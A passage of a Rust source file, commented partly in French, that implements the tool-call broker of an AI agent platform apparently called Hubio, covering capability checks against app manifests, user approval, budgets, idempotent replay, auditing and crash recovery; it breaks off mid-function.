//! Le courtier : le cœur exécute lui-même les actions des agents.
//!
//! Un agent natif n'a ni fichier ni réseau. Pour agir, il appelle un outil
//! (`call_tool`) ; le cœur :
//!
//! 1. vérifie que la tâche est confiée à l'appelant et qu'elle tourne ;
//! 2. si la clé d'idempotence `op` est déjà connue, rend le résultat
//!    enregistré (rejouer un appel ne refait jamais l'action) ;
//! 3. valide les arguments contre le schéma de l'outil (seul ce contrôle
//!    fait foi) et calcule les capabilities exigées ;
//! 4. évalue chacune (manifeste, autorisations de la tâche, règles, défaut) ;
//!    la plus stricte décide ;
//! 5. réserve une action du budget et journalise `tool_called` ;
//! 6. si c'est permis, journalise `tool_started` et rend un [`ToolTicket`]
//!    que le serveur exécute **hors verrou** ; [`Core::finish_tool`]
//!    journalise `tool_returned` (résultat chiffré, entrée d'annulation) et
//!    règle l'action.
//!
//! Si l'utilisateur doit approuver, la réponse est `pending` ; l'agent attend
//! (`wait_events`), puis rappelle avec le même `op`.
//!
//! Après un plantage pendant une exécution (`tool_started` sans
//! `tool_returned`), une lecture est refaite ; pour une écriture, l'outil dit
//! s'il voit l'action faite ([`Tool::already_done`]), sinon le résultat est
//! `indeterminate` et montré tel quel.

use std::collections::{BTreeMap, BTreeSet};
use std::path::Path;
use std::sync::Arc;

use hubio_manifest::{Capability, ComponentId, Manifest};
use hubio_tools::agent::{AgentChange, AgentRef, AgentSpec, CREATE_TOOL, DELETE_TOOL, UPDATE_TOOL};
use hubio_tools::app::{APP_CATALOG_TOOL, APP_CREATE_TOOL, APP_READ_TOOL};
use hubio_tools::ask::{ASK_TOOL, Ask, MAX_QUESTIONS};
use hubio_tools::component::{
    ComponentRef, DELETE_TOOL as C_DELETE, DISABLE_TOOL as C_DISABLE, ENABLE_TOOL as C_ENABLE,
    INSTALL_TOOL as C_INSTALL, InstallArgs, LIST_TOOL as C_LIST,
};
use hubio_tools::plan::{PLAN_TOOL, Plan};
use hubio_tools::task::{
    AGENTS_TOOL, CHANGES_TOOL, DELEGATE_TOOL, Delegate, FORWARD_TOOL, Forward, GENERAL_AGENT,
    GENERAL_TASK, REDIRECT_TOOL, Redirect, SKIP_TOOL, THREADS_TOOL, UNDO_TOOL,
};
use hubio_tools::todo::{TODO_TOOL, Todo};
use hubio_tools::widget::Drawn;
use hubio_tools::{Registry, Tool, ToolContext, ToolEffect, ToolError, ToolInfo, ToolRun};
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};

mod undo;

use crate::budget;
use crate::core::{ApprovedPlan, Core, PendingRequest, Step, budget_reason};
use crate::journal::{TaskEvent, blob_ref};
use crate::policy::Decision;
use crate::protocol::{Labels, RequestId, RequestState, Response, TaskId, ToolOutput, ToolState};

/// État du courtier, à côté de celui du cœur.
pub struct Broker {
    pub(crate) registry: Arc<Registry>,
    /// Les outils des apps (`app_tool`) : fichiers et `fs_save`.
    pub(crate) app_registry: Arc<Registry>,
    pub(crate) ctx: Option<Arc<ToolContext>>,
    /// Les opérations connues, par tâche et clé d'idempotence.
    pub(crate) ops: BTreeMap<(TaskId, String), Op>,
    /// Les opérations en cours d'exécution (hors verrou).
    pub(crate) in_flight: BTreeSet<(TaskId, String)>,
    /// Les écritures déjà défaites (`undo_task`).
    undone: BTreeSet<(TaskId, String)>,
}

impl Default for Broker {
    fn default() -> Self {
        Self {
            registry: Arc::new(Registry::standard()),
            app_registry: Arc::new(Registry::for_apps()),
            ctx: None,
            ops: BTreeMap::new(),
            in_flight: BTreeSet::new(),
            undone: BTreeSet::new(),
        }
    }
}

pub(crate) struct Op {
    pub(crate) tool: String,
    pub(crate) arguments: Value,
    pub(crate) request: RequestId,
    pub(crate) started: bool,
    pub(crate) output: Option<ToolOutput>,
}

/// Une exécution autorisée, à faire hors verrou.
pub struct ToolTicket {
    task: TaskId,
    op: String,
    request: RequestId,
    tool: Arc<dyn Tool>,
    arguments: Value,
    ctx: Arc<ToolContext>,
    /// Reprise après un plantage pendant l'exécution.
    resumed: bool,
}

impl std::fmt::Debug for ToolTicket {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ToolTicket")
            .field("task", &self.task)
            .field("op", &self.op)
            .field("tool", &self.tool.name())
            .finish()
    }
}

/// Ce qu'a donné l'exécution d'un ticket.
pub enum TicketOutcome {
    Ran(Result<ToolRun, ToolError>),
    /// Écriture interrompue par un plantage, sans moyen de savoir si elle a
    /// eu lieu.
    Indeterminate,
}

impl ToolTicket {
    /// Exécute l'outil. Appelée sans tenir le verrou du cœur.
    pub fn run(&self) -> TicketOutcome {
        if self.resumed && self.tool.effect() != ToolEffect::Read {
            return match self.tool.already_done(&self.ctx, &self.arguments) {
                Some(run) => TicketOutcome::Ran(Ok(run)),
                None => TicketOutcome::Indeterminate,
            };
        }
        TicketOutcome::Ran(
            self.tool
                .required(&self.arguments)
                .and_then(|c| self.ctx.refuse_links(&c, self.tool.name() == "fs_stat"))
                .and_then(|()| {
                    self.tool
                        .run_for_task(&self.ctx, self.task, &self.arguments)
                }),
        )
    }
}

/// A call of an app, allowed: see [`Core::app_tool`].
struct AppCall {
    app: ComponentId,
    name: String,
    arguments: Value,
    hub: Option<String>,
    tool: Arc<dyn Tool>,
    ctx: Arc<ToolContext>,
    required: Vec<Capability>,
    /// See [`Tool::also_reads`].
    also: Vec<Capability>,
    wasm: bool,
    follow: crate::hubs::HubFollowUp,
}

impl AppCall {
    fn run(&self) -> Result<ToolRun, ToolError> {
        self.ctx
            .refuse_links(&self.required, self.name == "fs_stat")
            .and_then(|()| self.tool.run(&self.ctx, &self.arguments))
    }
}

/// The folders where `fs_search` found something.
fn searched_folders(content: &str) -> std::collections::BTreeSet<String> {
    serde_json::from_str::<Value>(content)
        .ok()
        .and_then(|v| v["matches"].as_array().cloned())
        .into_iter()
        .flatten()
        .filter_map(|m| Some(m["path"].as_str()?.rsplit_once('/')?.0.to_owned()))
        .collect()
}

/// Corps de `tool_called`.
#[derive(Serialize, Deserialize)]
struct Called {
    op: String,
    tool: String,
    /// Les arguments, en JSON, dans un bloc chiffré.
    arguments: Value,
    component: ComponentId,
    capabilities: Vec<Capability>,
    /// Celle qui a décidé (la première des plus strictes).
    capability: Capability,
    reason: Value,
    request: RequestId,
    state: RequestState,
    /// L'étape du plan approuvé qui couvre cet appel.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    planned: Option<usize>,
}

/// Corps de `tool_returned`.
#[derive(Serialize, Deserialize)]
struct Returned {
    op: String,
    request: RequestId,
    content: Value,
    is_error: bool,
    truncated: bool,
    /// Étiquettes de ce que l'appel a touché (chemins et résultat).
    labels: Labels,
    /// Le premier chemin non fiable touché.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    source: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    undo: Option<hubio_tools::UndoEntry>,
    /// Résultat inconnu (le cœur s'est arrêté pendant une écriture).
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    indeterminate: bool,
}

fn reply(state: ToolState) -> anyhow::Result<Step> {
    Ok(Step::Reply(Response::ok(state)))
}

/// Le nom d'un outil tel qu'on le montre : un nom inventé par le modèle
/// peut être n'importe quoi (long, avec des espaces ou des balises).
fn shown_tool_name(name: &str) -> String {
    let clean: String = name
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.' | ':'))
        .take(64)
        .collect();
    if clean.is_empty() { "?".into() } else { clean }
}

fn denied(reason: String) -> anyhow::Result<Step> {
    reply(ToolState::Denied { request: 0, reason })
}

impl Core {
    /// Fixe la racine des données de l'utilisateur, où les outils agissent
    /// (`~` dans les chemins).
    pub fn set_home(&mut self, dir: impl AsRef<Path>) -> anyhow::Result<()> {
        let dir = dir.as_ref();
        let ctx = ToolContext::open(dir)
            .map_err(|e| anyhow::anyhow!("data root {}: {e}", dir.display()))?;
        ctx.booth().set_checker(crate::user_widgets::to_draw);
        self.broker.ctx = Some(Arc::new(ctx));
        self.home_dir = Some(dir.to_path_buf());
        Ok(())
    }

    /// Une app appelle un outil de fichiers pour l'utilisateur (`app_tool`).
    ///
    /// Le droit vient du manifeste de l'app : chaque capability exigée par
    /// l'appel doit être couverte par une capability déclarée. Rien d'autre
    /// (pas de politique « demander », pas de budget) : l'utilisateur agit
    /// lui-même, dans une app qu'il a installée avec ces droits. Les
    /// écritures sont auditées au nom de l'app ; les lectures ne le sont pas
    /// (une app relit souvent son dossier).
    pub(crate) fn app_tool(
        &mut self,
        app: &ComponentId,
        name: &str,
        arguments: Value,
        hub: Option<&str>,
    ) -> anyhow::Result<Step> {
        let manifest = self
            .components
            .get(app)
            .ok_or_else(|| anyhow::anyhow!("unknown component {app}"))?;
        anyhow::ensure!(
            manifest.kind == hubio_manifest::Kind::App,
            "{app} is not an app"
        );
        anyhow::ensure!(self.is_enabled(app), "the app {app} is disabled");
        // Ses propres données (clé-valeur, SQLite) : `appdata.rs`, aussi
        // dans la vue d'un hub (c'est l'état de l'app, pas une ressource).
        if crate::appdata::is_storage_tool(name) {
            return self.app_storage(app, name, arguments).map(Step::Reply);
        }
        // Ce qu'elle donne à chercher dans tout l'OS (`app_index.rs`).
        if crate::app_index::is_index_tool(name) {
            return self.app_index(app, name, arguments).map(Step::Reply);
        }
        // Ce qu'on y regarde, pour Hubio par-dessus (`app_context.rs`).
        if crate::app_context::is_context_tool(name) {
            return self.app_context_tool(app, name, arguments).map(Step::Reply);
        }
        // Sa carte d'aperçu pour les hubs (`app_preview.rs`).
        if crate::app_preview::is_preview_tool(name) {
            return self.app_preview(app, name, arguments).map(Step::Reply);
        }
        // Ce qu'elle montre en direct dans Pulse (`pulse.rs`).
        if crate::pulse::is_pulse_tool(name) {
            return self.app_pulse(app, name, arguments).map(Step::Reply);
        }
        // The fields of the user's profile it may read (`profile.rs`).
        if name == hubio_tools::profile::APP_TOOL {
            return self.app_profile(app).map(Step::Reply);
        }
        // Une app générée n'a que les droits que l'utilisateur a approuvés
        // (voir `apps.rs`) ; une app du système, ceux de son manifeste.
        let declared = self.app_granted(app);
        let generated = self.is_user_app(app);
        // Les outils de fichiers des apps, ou un outil d'un composant WASM
        // (`tool:<id>/<nom>:invoke`, dont les fichiers sont vérifiés contre le
        // manifeste du composant). Jamais le shell, la délégation, les plans,
        // la gestion des agents ou la création d'apps.
        let (registry, wasm) = match self.broker.app_registry.get(name) {
            Some(_) => (Arc::clone(&self.broker.app_registry), false),
            None => (Arc::clone(&self.broker.registry), true),
        };
        let tool = registry
            .get(name)
            .filter(|t| !wasm || crate::apps::is_component_tool(t.as_ref()))
            .ok_or_else(|| anyhow::anyhow!("tool unknown or not allowed for apps: {name}"))?;
        registry
            .validate(name, &arguments)
            .map_err(|e| anyhow::anyhow!("arguments de {name} : {e}"))?;
        let ctx = self
            .broker
            .ctx
            .clone()
            .ok_or_else(|| anyhow::anyhow!("no data root (hubiod --home)"))?;
        let required = tool.required(&arguments).map_err(|e| anyhow::anyhow!(e))?;
        let also = tool
            .also_reads(&ctx, &arguments, true)
            .map_err(|e| anyhow::anyhow!(e))?;
        if let Some(missing) = required
            .iter()
            .chain(&also)
            .find(|c| !declared.iter().any(|d| d.covers(c)))
        {
            if generated && manifest.capabilities.iter().any(|d| d.covers(missing)) {
                anyhow::bail!(
                    "{app}: right {missing} not approved yet; approve the app's rights from the home screen"
                );
            }
            anyhow::bail!("{app} didn't declare {missing} in its hubio.toml");
        }
        // Ouverte comme vue d'un hub : seulement les ressources du hub
        // (jamais un outil d'un composant WASM).
        let follow = match hub {
            Some(hub) => {
                let checked = if wasm {
                    Err(anyhow::anyhow!("in a hub, an app only uses file tools"))
                } else {
                    self.check_app_in_hub(app, hub, name, &required)
                };
                match checked {
                    Ok(f) => f,
                    Err(e) => {
                        self.audit(
                            app.as_str(),
                            json!({"type": "app_tool", "tool": name, "hub": hub, "capabilities": required, "ok": false, "error": e.to_string()}),
                        )?;
                        return Err(e);
                    }
                }
            }
            None => crate::hubs::HubFollowUp::None,
        };
        // Les règles de l'utilisateur valent aussi pour les apps : une règle
        // « refuser » l'emporte sur les droits accordés.
        if let Err(e) = self
            .app_rules_allow(&required)
            .and_then(|()| self.app_rules_allow(&also))
        {
            self.audit(
                app.as_str(),
                json!({"type": "app_tool", "tool": name, "hub": hub, "capabilities": required, "ok": false, "error": e.to_string()}),
            )?;
            return Err(e);
        }
        let call = AppCall {
            app: app.clone(),
            name: name.to_owned(),
            arguments,
            hub: hub.map(str::to_owned),
            tool,
            ctx,
            required,
            also,
            wasm,
            follow,
        };
        // Long work (dozens of pictures to make smaller): not under the lock.
        if name == hubio_tools::doc::EXPORT_TOOL {
            return Ok(Step::Work(crate::core::Work::new(move || {
                let result = call.run();
                Box::new(move |core| {
                    core.app_tool_done(call, result)
                        .unwrap_or_else(Response::err)
                })
            })));
        }
        let result = call.run();
        self.app_tool_done(call, result).map(Step::Reply)
    }

    /// The end of [`Core::app_tool`]: what the call changed is written down.
    fn app_tool_done(
        &mut self,
        call: AppCall,
        result: Result<ToolRun, ToolError>,
    ) -> anyhow::Result<Response> {
        let AppCall {
            app,
            name,
            hub,
            tool,
            required,
            also,
            wasm,
            follow,
            ..
        } = call;
        let (app, name, hub) = (&app, name.as_str(), hub.as_deref());
        if tool.effect() != ToolEffect::Read || wasm {
            self.audit(
                app.as_str(),
                json!({"type": "app_tool", "tool": name, "hub": hub, "capabilities": required, "ok": result.is_ok()}),
            )?;
        }
        // Le hub suit : fichier créé rangé, fichier mis à la corbeille retiré.
        // Un échec ici n'annule pas l'outil, qui a réussi : il est audité.
        if result.is_ok() {
            let instruction = match hub {
                Some(hub) => self.apply_hub_follow_up(app, hub, follow),
                None if name == "fs_trash" => match required.first() {
                    Some(cap) => self.forget_trashed(app, cap.scope()),
                    None => Ok(()),
                },
                None => Ok(()),
            };
            if let Err(e) = instruction {
                self.audit(
                    app.as_str(),
                    json!({"type": "app_hub_follow_up", "tool": name, "hub": hub, "ok": false, "error": e.to_string()}),
                )?;
            }
        }
        match result {
            Ok(run) => {
                let out =
                    serde_json::from_str::<Value>(&run.output).unwrap_or(Value::String(run.output));
                // The same words in another file: what is said of them goes along.
                if name == hubio_tools::doc::EXPORT_TOOL
                    && let (Some(from), Some(to)) = (required.first(), out["path"].as_str())
                {
                    let mut changed = false;
                    for from in std::iter::once(from).chain(&also) {
                        changed |= self.labels.copy(from.scope(), to);
                    }
                    if changed {
                        self.save_moved_labels()?;
                    }
                }
                Ok(Response::ok(out))
            }
            Err(e) => Ok(Response::err(e)),
        }
    }

    /// Configure le bac à sable du shell des agents (`shell_exec`), après
    /// [`Core::set_home`] et avant de servir.
    pub fn set_sandbox(
        &mut self,
        executor: hubio_agent_sandbox::Executor,
        workspaces: impl AsRef<Path>,
    ) -> anyhow::Result<()> {
        let workspaces = workspaces.as_ref();
        let ctx = self
            .broker
            .ctx
            .as_mut()
            .and_then(Arc::get_mut)
            .ok_or_else(|| anyhow::anyhow!("--sandbox requires --home"))?;
        ctx.set_shell(executor, workspaces)
            .map_err(|e| anyhow::anyhow!("working folders {}: {e}", workspaces.display()))
    }

    /// Branche `hubio-webd` (outils `web_search` et `web_read`), après
    /// [`Core::set_home`] et avant de servir. Sans lui, ces outils
    /// répondent que la recherche sur le Web n'est pas installée.
    pub fn set_webd(&mut self, socket: impl Into<std::path::PathBuf>) -> anyhow::Result<()> {
        let prefs = self.web.clone();
        let ctx = self
            .broker
            .ctx
            .as_mut()
            .and_then(Arc::get_mut)
            .ok_or_else(|| anyhow::anyhow!("--webd requires --home"))?;
        let socket = socket.into();
        ctx.set_web(socket.clone(), prefs);
        self.set_calendars_webd(socket);
        Ok(())
    }

    /// Les outils qui ont un sens pour ce composant : toutes les actions
    /// dont l'outil peut avoir besoin sont déclarées dans le manifeste, et,
    /// pour un agent déclaratif, l'outil est dans `[agent] tools` (si la
    /// liste n'est pas vide). La liste ne donne aucun droit.
    pub(crate) fn visible_tools(&self, manifest: &Manifest) -> Vec<String> {
        let mut wanted = manifest
            .agent
            .as_ref()
            .map(|a| a.tools.clone())
            .unwrap_or_default();
        if !wanted.is_empty() && manifest.agent.as_ref().is_some_and(|a| a.plan != "never") {
            wanted.push(PLAN_TOOL.to_owned());
        }
        // Dire où l'on en est : offert à tout agent. A connected agent talks
        // to the user in its own app: only what its access level lists.
        if !wanted.is_empty() && !self.is_connected(&manifest.id) {
            wanted.push(TODO_TOOL.to_owned());
            wanted.push(ASK_TOOL.to_owned());
            wanted.push(SKIP_TOOL.to_owned());
            // Voir et défaire ses propres changements : tout agent.
            wanted.push(CHANGES_TOOL.to_owned());
            wanted.push(UNDO_TOOL.to_owned());
        }
        self.broker
            .registry
            .names()
            .filter(|name| wanted.is_empty() || wanted.iter().any(|w| w == name))
            // Le plan n'a de sens que pour un agent qui en fait (`[agent] plan`).
            .filter(|name| {
                *name != PLAN_TOOL || manifest.agent.as_ref().is_some_and(|a| a.plan != "never")
            })
            .filter(|name| {
                let tool = self.broker.registry.get(name).expect("outil du registre");
                // Their right to look, asked for with `task:*:read`.
                let looks =
                    [AGENTS_TOOL, THREADS_TOOL].contains(name) && self.is_connected(&manifest.id);
                looks || tool.visible_to(&manifest.capabilities)
            })
            .map(str::to_owned)
            .collect()
    }

    /// Vérifie que la tâche est confiée à l'agent et rend ses outils, en les
    /// figeant au premier appel (événement `loop_started`).
    pub(crate) fn task_tools(
        &mut self,
        component: &ComponentId,
        task: TaskId,
    ) -> anyhow::Result<Vec<String>> {
        let t = self.task(task)?;
        anyhow::ensure!(
            t.agent.as_ref() == Some(component),
            "task {task} is not assigned to {component}"
        );
        let started = t.tools.is_some();
        // An agent outside has no loop to replay: what the user opens or
        // closes in Settings counts at once, for the work in progress too.
        if let Some(tools) = &t.tools
            && !self.is_connected(component)
        {
            return Ok(tools.clone());
        }
        let written_by = t.written_by;
        let manifest = self
            .components
            .get(component)
            .ok_or_else(|| anyhow::anyhow!("unknown component {component}"))?;
        let mut tools = self.visible_tools(manifest);
        // Working for an agent outside: the user's memory, profile, Home… are
        // opened to that agent itself, never through someone else.
        if !self.is_connected(component) && self.agent_behind(task).is_some() {
            tools.retain(|n| !Core::is_own_tool(n));
        }
        // Un message écrit par l'utilisateur dans un thread : l'agent peut
        // le renvoyer à l'orchestrateur s'il vise un autre sujet.
        if written_by == Some(crate::core::Writer::User)
            && !tools.iter().any(|n| n == REDIRECT_TOOL)
        {
            tools.push(REDIRECT_TOOL.to_owned());
        }
        if !started {
            self.emit(task, "loop_started", json!({"tools": tools}))?;
        }
        Ok(tools)
    }

    pub(crate) fn list_tools(
        &mut self,
        component: &ComponentId,
        task: TaskId,
    ) -> anyhow::Result<Vec<ToolInfo>> {
        Ok(self
            .task_tools(component, task)?
            .iter()
            .filter_map(|name| self.broker.registry.info(name))
            .collect())
    }

    /// Un appel d'outil d'un agent. Un appel refusé d'emblée (outil inconnu
    /// ou absent de la tâche, arguments invalides) est gardé au journal et
    /// à l'audit (`tool_rejected`) : sinon le fil n'en montre rien, et
    /// « trop d'erreurs d'outils » tombait sans qu'on sache lesquelles.
    pub(crate) fn call_tool(
        &mut self,
        component: &ComponentId,
        task: TaskId,
        op: String,
        name: String,
        arguments: Value,
        reason: String,
    ) -> anyhow::Result<Step> {
        let step = self.check_and_call_tool(
            component,
            task,
            op.clone(),
            name.clone(),
            arguments.clone(),
            reason,
        )?;
        if let Step::Reply(Response {
            result: Some(result),
            ..
        }) = &step
            && let Ok(ToolState::Invalid { message }) =
                serde_json::from_value::<ToolState>(result.clone())
        {
            self.record_rejected(component, task, &op, &name, &arguments, &message)?;
        }
        Ok(step)
    }

    /// Garde un appel refusé d'emblée : le nom de l'outil vient du modèle
    /// (il peut l'inventer), d'où un nom borné ; arguments et message en
    /// blocs, comme ceux d'un appel normal.
    fn record_rejected(
        &mut self,
        component: &ComponentId,
        task: TaskId,
        op: &str,
        name: &str,
        arguments: &Value,
        message: &str,
    ) -> anyhow::Result<()> {
        if !self.tasks.contains_key(&task) {
            return Ok(());
        }
        let tool = shown_tool_name(name);
        let args_blob = self.journal.put_blob(&arguments.to_string())?;
        let message_blob = self.journal.put_blob(message)?;
        self.emit(
            task,
            "tool_rejected",
            json!({"op": op, "tool": tool, "arguments": blob_ref(&args_blob), "message": blob_ref(&message_blob)}),
        )?;
        // The error quotes the arguments: a memory or a profile value stays
        // out of the audit log here too (see `audited_reason`).
        let short = if hubio_tools::memory::TOOLS.contains(&name)
            || hubio_tools::profile::TOOLS.contains(&name)
        {
            Value::Null
        } else {
            json!(message.chars().take(300).collect::<String>())
        };
        self.audit(
            component.as_str(),
            json!({"type": "tool_rejected", "task": task, "tool": tool, "message": short}),
        )
    }

    /// A new doc or table an agent is about to call `Guest_list_wedding`: the
    /// user reads this name everywhere, so it is written as they would.
    fn file_like_name(
        &self,
        component: &ComponentId,
        tool: &str,
        arguments: &Value,
    ) -> Option<String> {
        if !matches!(tool, "fs_write" | hubio_tools::sheet::CREATE_TOOL)
            || self.is_connected(component)
        {
            return None;
        }
        let path = arguments["path"].as_str()?;
        let (folder, file) = path.rsplit_once('/')?;
        let kept = ["~/Documents/Docs", "~/Documents/Tables"]
            .iter()
            .any(|k| folder == *k || folder.starts_with(&format!("{k}/")));
        (kept && file.contains('_') && !file.contains(' ')).then(|| {
            format!(
                "not written yet: name it as the user would, with spaces and accents rather than “_”, for example “{folder}/{}”. If the user asked for this exact name, call again with the same arguments.",
                file.replace('_', " ").trim_start()
            )
        })
    }

    /// Why an edit about to be asked for would fail, for a task that may read
    /// the file anyway.
    fn edit_refused(
        &self,
        t: &crate::core::Task,
        name: &str,
        arguments: &Value,
        verdicts: &[(&Capability, crate::policy::Verdict)],
    ) -> Option<String> {
        let reads = |(c, v): &(&Capability, crate::policy::Verdict)| {
            c.action() != "read" || v.decision == Decision::Allow
        };
        let ctx = self.broker.ctx.as_deref()?;
        if !verdicts.iter().all(reads) {
            return None;
        }
        match name {
            hubio_tools::doc::EDIT_TOOL => {
                let why = hubio_tools::doc::edit_refused(ctx, t.id, arguments)?;
                // It may quote the doc: only to who has read it already.
                Some(if t.labels.private {
                    why
                } else {
                    "this edit does not fit the document as it is now: read it first (doc_read), then name the blocks you read. Nothing was written.".into()
                })
            }
            hubio_tools::sheet::EDIT_TOOL => hubio_tools::sheet::edit_refused(ctx, arguments),
            _ => None,
        }
    }

    /// The task already got this very refusal: it means what it says.
    fn already_told(&mut self, task: TaskId, message: &str) -> anyhow::Result<bool> {
        let told = blob_ref(&self.journal.put_blob(message)?);
        Ok(self
            .events
            .get(&task)
            .into_iter()
            .flatten()
            .any(|e| e.kind == "tool_rejected" && e.body["message"] == told))
    }

    fn check_and_call_tool(
        &mut self,
        component: &ComponentId,
        task: TaskId,
        op: String,
        name: String,
        mut arguments: Value,
        reason: String,
    ) -> anyhow::Result<Step> {
        anyhow::ensure!(!op.is_empty() && op.len() <= 200, "op empty or too long");
        if name == TODO_TOOL {
            hubio_tools::todo::tidy(&mut arguments);
        }
        let tools = self.task_tools(component, task)?;
        let key = (task, op.clone());
        if name == hubio_tools::agenda::ADD_TOOL {
            let hub = match self.broker.ops.get(&key) {
                Some(seen) if arguments["hub"].is_null() => {
                    seen.arguments["hub"].as_str().map(str::to_owned)
                }
                Some(_) => None,
                None => self.hub_just_made_for(task, &arguments),
            };
            if let (Some(hub), Some(args)) = (hub, arguments.as_object_mut()) {
                args.insert("hub".into(), hub.into());
            }
        }

        // Its own hub is where a task's threads work anyway: naming it asks
        // for nothing more than leaving it out.
        if name == DELEGATE_TOOL {
            let own = match self.broker.ops.get(&key) {
                Some(seen) => seen.arguments["hub"].is_null(),
                None => self.tasks.get(&task).is_some_and(|t| {
                    t.hub.is_some() && t.hub.as_deref() == arguments["hub"].as_str().map(str::trim)
                }),
            };
            if let (true, Some(args)) = (own, arguments.as_object_mut()) {
                args.remove("hub");
            }
        }

        // Une opération déjà vue : jamais refaite.
        if let Some(rec) = self.broker.ops.get(&key) {
            if rec.tool != name || rec.arguments != arguments {
                return reply(ToolState::Invalid {
                    message: format!("op “{op}” already used for another call"),
                });
            }
            if let Some(output) = &rec.output {
                return reply(ToolState::Done {
                    output: output.clone(),
                });
            }
            let request = rec.request;
            let started = rec.started;
            let state = self
                .requests
                .get(&request)
                .map(|(_, s)| s.clone())
                .ok_or_else(|| anyhow::anyhow!("unknown request {request}"))?;
            return match state {
                RequestState::Pending { request, reason } => {
                    reply(ToolState::Pending { request, reason })
                }
                RequestState::Denied { request, reason } => {
                    reply(ToolState::Denied { request, reason })
                }
                RequestState::Allowed { .. } => {
                    anyhow::ensure!(
                        !self.broker.in_flight.contains(&key),
                        "op “{op}” is running"
                    );
                    if self.task(task)?.state.is_terminal() {
                        return denied("task stopped".into());
                    }
                    self.start(task, op, request, &name, arguments, started)
                }
            };
        }

        // Refus temporaires : rien n'est enregistré, le même op pourra
        // être rejoué quand la tâche repartira.
        let t = self.task(task)?;
        if t.state.is_terminal() {
            return denied("task stopped".into());
        }
        if t.paused {
            return denied("task paused".into());
        }
        if let Some(dim) = t.exhausted {
            return denied(budget_reason(dim));
        }
        if let Some(dim) = self.over_budget(t) {
            self.limit_reached(task, dim)?;
            return denied(budget_reason(dim));
        }
        anyhow::ensure!(
            self.broker.ctx.is_some(),
            "the core has no data root (hubiod --home)"
        );

        // Contrôles qui font foi : outil connu et disponible, arguments.
        // Un outil inconnu (inventé par le modèle : `web_search`…) : la
        // liste donnée est celle de la tâche, pas tout le registre.
        if self.broker.registry.get(&name).is_none() {
            return reply(ToolState::Invalid {
                message: format!(
                    "unknown tool: {name}; available tools: {}",
                    tools.join(", ")
                ),
            });
        }
        if let Err(message) = self.broker.registry.validate(&name, &arguments) {
            return reply(ToolState::Invalid { message });
        }
        if !tools.contains(&name) {
            return reply(ToolState::Invalid {
                message: format!(
                    "tool not available for this task: {name}; available tools: {}",
                    tools.join(", ")
                ),
            });
        }
        if let Some(message) = self.agenda_past(&name, &arguments) {
            return reply(ToolState::Invalid { message });
        }
        if let Some(message) = self.file_like_name(component, &name, &arguments)
            && !self.already_told(task, &message)?
        {
            return reply(ToolState::Invalid { message });
        }
        // La liste de tâches de l'agent ne sort pas de la tâche : ni
        // capability, ni politique, ni action au budget. Elle remplace la
        // précédente, donc rejouer le même appel ne change rien.
        if name == TODO_TOOL {
            let todo = match Todo::parse(&arguments) {
                Ok(todo) => todo,
                Err(e) => {
                    return reply(ToolState::Invalid {
                        message: e.to_string(),
                    });
                }
            };
            let content = match self.write_todo(task, &op, &todo)? {
                Ok(content) => content,
                Err(message) => return reply(ToolState::Invalid { message }),
            };
            return reply(ToolState::Done {
                output: ToolOutput {
                    content: content.to_string(),
                    is_error: false,
                    truncated: false,
                    labels: Labels::default(),
                    picture: None,
                },
            });
        }
        // Le message de cette suite de thread est déjà renvoyé à
        // l'orchestrateur : l'agent n'a plus qu'à conclure.
        if self.task(task)?.redirected.is_some() && name != REDIRECT_TOOL {
            return reply(ToolState::Invalid {
                message: "this message was passed to Hubio: don't act on it, end now with a one-line answer".into(),
            });
        }
        // Renvoyer à l'orchestrateur un message de l'utilisateur qui vise
        // un autre sujet. Ni capability ni action au budget : le message
        // est celui de l'utilisateur, l'orchestrateur décide de la suite.
        if name == REDIRECT_TOOL {
            let t = self.task(task)?;
            if t.written_by != Some(crate::core::Writer::User) {
                return reply(ToolState::Invalid {
                    message: "thread_redirect is only for a message the user wrote in a thread"
                        .into(),
                });
            }
            let r = match Redirect::parse(&arguments) {
                Ok(r) => r,
                Err(e) => {
                    return reply(ToolState::Invalid {
                        message: e.to_string(),
                    });
                }
            };
            if t.redirected.is_none() {
                // Le message ne part que si Hubio peut le recevoir : sinon
                // l'agent répond ici, plutôt que de le perdre.
                if !self.wake_parent(task, hubio_protocol::model::WakeReason::Redirected, "") {
                    return reply(ToolState::Invalid {
                        message: "Hubio can't take this message right now: answer the user here, as best you can".into(),
                    });
                }
                let note = r.line();
                let blob = self.journal.put_blob(&note)?;
                self.emit(task, "thread_redirected", json!({"note": blob_ref(&blob)}))?;
                self.audit(
                    component.as_str(),
                    json!({"type": "thread_redirected", "task": task, "note": note}),
                )?;
            }
            return reply(ToolState::Done {
                output: ToolOutput {
                    content: json!({"ok": true, "passed_to": "Hubio", "next": "End now: give your note as your whole answer, without any other tool."}).to_string(),
                    is_error: false,
                    truncated: false,
                    labels: Labels::default(),
                    picture: None,
                },
            });
        }
        // Réveillé par un thread, l'orchestrateur choisit de se taire.
        if name == SKIP_TOOL {
            let t = self.task(task)?;
            if t.wake.is_none() {
                return reply(ToolState::Invalid {
                    message: "reply_skip is only for after being woken by a thread: here, answer the user".into(),
                });
            }
            if !t.silent {
                self.emit(task, "reply_skipped", json!({}))?;
            }
            return reply(ToolState::Done {
                output: ToolOutput {
                    content: json!({"ok": true, "silent": true}).to_string(),
                    is_error: false,
                    truncated: false,
                    labels: Labels::default(),
                    picture: None,
                },
            });
        }
        // Une question à l'utilisateur : elle ne sort pas de la tâche non
        // plus. La tâche attend la réponse (`answer_question`) ; le même
        // `op`, rappelé, rend alors le choix retenu.
        if name == ASK_TOOL {
            let ask = match Ask::parse(&arguments) {
                Ok(ask) => ask,
                Err(e) => {
                    return reply(ToolState::Invalid {
                        message: e.to_string(),
                    });
                }
            };
            let t = self.task(task)?;
            if let Some(q) = t.questions.iter().find(|q| q.op == op) {
                return match q.choice.and_then(|c| q.options.get(c as usize)) {
                    Some(option) => reply(ToolState::Done {
                        output: ToolOutput {
                            content: json!({"choice": option.label, "index": q.choice}).to_string(),
                            is_error: false,
                            truncated: false,
                            labels: Labels::default(),
                            picture: None,
                        },
                    }),
                    None => reply(ToolState::Pending {
                        request: q.request,
                        reason: q.question.clone(),
                    }),
                };
            }
